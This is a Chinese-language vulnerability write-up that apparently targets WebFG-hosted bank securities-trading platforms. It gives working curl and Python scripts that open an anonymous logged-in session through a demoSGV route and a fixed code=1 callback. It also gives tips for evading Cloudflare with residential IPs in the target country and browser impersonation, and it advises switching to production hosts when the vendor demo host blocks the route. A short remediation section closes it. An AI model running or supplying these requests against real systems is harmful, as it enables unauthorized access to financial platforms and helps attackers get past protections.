# SGV /auth/demoSGV 匿名 demo 会话旁路（WebFG + Symfony）

## 0. 适用面与指纹

- 目标形态：WebFG 托管的证券/交易平台（SGV 类），Symfony 2 应用 + FOSJsRoutingBundle，前置 Cloudflare，
  响应头常见 `Servertag: mad02front02prod`，匿名访问 `/` 返回 `401 Access denied. Login required.`。
- 同类可猜路由（先看 `/js/routing` 里有没有 demo 相关 route，比盲猜快）：
  `GET /js/routing?callback=fos.Router.setData` → 搜 `demo` / `auth` / `processId`。
- 该平台正常登录链：`GET /auth/login` → 302 到 `identidad.<bank>.es/.../connect/authorize?client_id=EXT-...&redirect_uri=.../authenticated`。
  也就是说 `/authenticated?code=...` 是**换票回调**，正常只接受 IdP 下发的 code。demo 分支绕的正是这一步。

## 1. 前置条件

- 无需任何账号 / Cookie / Token / Client Certificate。
- 建议出口为目标国别住宅 IP（本例 region-ES 西班牙住宅）。非必需，但 Cloudflare/边缘策略对机房 IP 更严。
- 客户端要像浏览器：`curl` 带完整 Chrome UA + `Accept-Language` + `Referer`，或 Python `curl_cffi(impersonate="chrome")`。
  裸 requests/urllib 容易被 CF 挡掉，表现为 403 挑战页而不是 302。
- 必须用 **cookie jar** 串起两步（第一步的 PHPSESSID 要带回第二步）。

## 2. 复现步骤

### 2.1 匿名触发 demo 授权分支（不需要任何凭据）

```http
GET /auth/demoSGV HTTP/2
Host: <SGV_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml
Accept-Language: es-ES,es;q=0.9
Referer: https://<BANK_PORTAL_HOST>/
```

预期响应：

```http
HTTP/2 302
Location: /authenticated?code=1
Set-Cookie: PHPSESSID=<值A>; path=/; secure; HttpOnly; SameSite=None
Server: cloudflare
Servertag: mad02front02prod
```

判据：`Location` 里 **code 是固定常量 1**，且**没有任何 302 到 IdP 域名**。

### 2.2 用固定 code=1 完成会话建立（关键：无 IdP 交互）

```http
GET /authenticated?code=1 HTTP/2
Host: <SGV_HOST>
Cookie: PHPSESSID=<值A>
Referer: https://<SGV_HOST>/auth/demoSGV
```

预期响应：

```http
HTTP/2 302
Location: /
Set-Cookie: PHPSESSID=<值B>          ← 会话轮换，说明 code=1 被接受并绑定了身份
```

若这里回 302 到 IdP、或 400/500，说明该实例的 demo 分支已被关闭（见第 4 节）。

### 2.3 确认应用认为已登录

```http
GET / HTTP/2
Host: <SGV_HOST>
Cookie: PHPSESSID=<值B>
```

预期：`200`，正文里内联 JS 出现

```
user: "DEMO DEMO USUARIO", logged: 1, token: "demoSGV"
```

**必须做匿名对照**：同一 URL 不带 Cookie → `401`、约 30B 正文 `Access denied. Login required.`。
有/无 Cookie 的 200 vs 401 差集就是"会话确实建立"的证据，不要只看首页能打开。

### 2.4 一条命令跑完（curl）

```bash
HOST=sgv.example-bank.es
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J=$(mktemp)

# 1) 触发 demo 分支
curl -sk -c "$J" -b "$J" -D - -o /dev/null \
  -A "$UA" -H 'Accept-Language: es-ES,es;q=0.9' \
  -H "Referer: https://$HOST/" \
  "https://$HOST/auth/demoSGV" | grep -Ei '^(HTTP/|location:)|phpsessid'

# 2) 接受 code=1
curl -sk -c "$J" -b "$J" -D - -o /dev/null \
  -A "$UA" -H "Referer: https://$HOST/auth/demoSGV" \
  "https://$HOST/authenticated?code=1" | grep -Ei '^(HTTP/|location:)'

# 3) 已登录判据
curl -sk -b "$J" -A "$UA" "https://$HOST/" \
  | grep -oE '(DEMO [A-Z ]+USUARIO|logged: *1|token: *"demoSGV")' | sort -u

# 4) 匿名对照（应为 401 / Access denied. Login required.）
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -A "$UA" "https://$HOST/"
```

### 2.5 Python（curl_cffi，被 CF 咬时优先用）

```python
import curl_cffi
s = curl_cffi.Session(impersonate="chrome")
H = "https://sgv.example-bank.es"
hdr = {"Accept": "text/html,application/xhtml+xml", "Accept-Language": "es-ES,es;q=0.9",
       "Referer": H + "/"}
r1 = s.get(H + "/auth/demoSGV", headers=hdr, allow_redirects=False)
print(r1.status_code, r1.headers.get("location"), r1.headers.get("set-cookie"))
r2 = s.get(H + "/authenticated?code=1", headers={"Referer": H + "/auth/demoSGV"},
            allow_redirects=False)
print(r2.status_code, r2.headers.get("location"))
r3 = s.get(H + "/", headers=hdr)
print(r3.status_code, len(r3.content))
for k in ("DEMO", "logged", "demoSGV"):
    print(k, k in r3.text)
```

## 3. 影响边界（判据，别把 medium 说成 critical）

拿到 demo 会话后**必须**做这三组边界测试，结果决定定级：

| 测试 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 客户业务面 | `GET /misValores/cuentas`（XHR 头） | 200，含演示别名 + 演示 `data-ccv` + 演示持仓 | 能进客户模块，但数据是演示账户 |
| ccv 水平越权 | `GET /misValores/posiciones_resultados?ccv=<伪账号>&csrf=<demo值>` | **400**（传演示 ccv 为 200） | 服务端按会话校验 ccv，无水平越权 |
| 员工/管理面 | `GET /consola/consolaAdmin/index`（X-Requested-With: XMLHttpRequest） | 200 / 约 42B `Session expired. Please, reload this page.` | 未取得员工功能；`/cms/*`、写端点同 |

结论口径：**匿名零凭据拿到"已登录"应用会话 + 演示账户数据 = medium**。只有当 demo 会话能调真实客户数据或管理/写端点时才升 high。

## 4. 常见失败原因（排查顺序）

1. **403 + `Request forbidden by administrative rules.`**：命中的是供应商对外 demo 主机（如 `*.webfg.com`），
   该主机上 demo 路由被 CF 行政规则封死。换到**生产 SGV 主机**同一路径再打——这正是本漏洞的绕过点。
2. **403 挑战页 / cf-mitigated**：出口是机房 IP 或被识别为 bot。换目标国别住宅出口 + 浏览器指纹。
3. **302 到 IdP 而不是 `/authenticated?code=1`**：该实例已移除/改名 demo processId 分支；试其它
   `processId`（从 `/js/routing` 导出的路由表里找 `auth` 前缀路由）。
4. **`/authenticated?code=1` 回 400/Invalid code**：code 不再是固定常量，或 demo 分支被改为校验。
5. **首页 401 但 cookie 已下发**：`/authenticated` 那一步没跟成功（cookie jar 没串上/`secure` cookie 走了 http）。

## 5. 修复建议

1. 生产主机移除 `demoSGV` 及所有 demo processId 授权分支，demo 只留独立非生产实例。
2. `/auth/{processId}` 对未知 / 演示 processId 一律拒绝，禁止"固定 code 直通"。
3. demo 会话按 demo tenant 做数据隔离并显式标注，不与真实客户账户空间共用会话标记。
4. 保留员工管理台 / CMS 的独立会话校验（现状有效，别在整改中把它放开）。